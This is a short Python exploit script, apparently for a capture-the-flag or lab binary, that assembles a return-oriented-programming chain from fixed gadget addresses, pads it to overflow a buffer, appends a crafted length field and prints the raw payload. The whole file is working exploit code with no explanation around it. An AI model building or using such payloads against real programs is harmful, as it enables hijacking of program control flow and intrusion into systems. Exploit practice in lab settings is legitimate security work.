#!/usr/bin/env python3
import sys
rop=(0x4018A3).to_bytes(8,"little")
rop+=(4).to_bytes(8,"little")
rop+=(0x4018B0).to_bytes(8,"little")
rop+=(0x401677).to_bytes(8,"little")
rop+=(0x401677).to_bytes(8,"little")
payload=rop+b"C"*(128-len(rop))+b"B"*128
payload+=(168).to_bytes(4,"little")
sys.stdout.buffer.write(payload+b"\n")
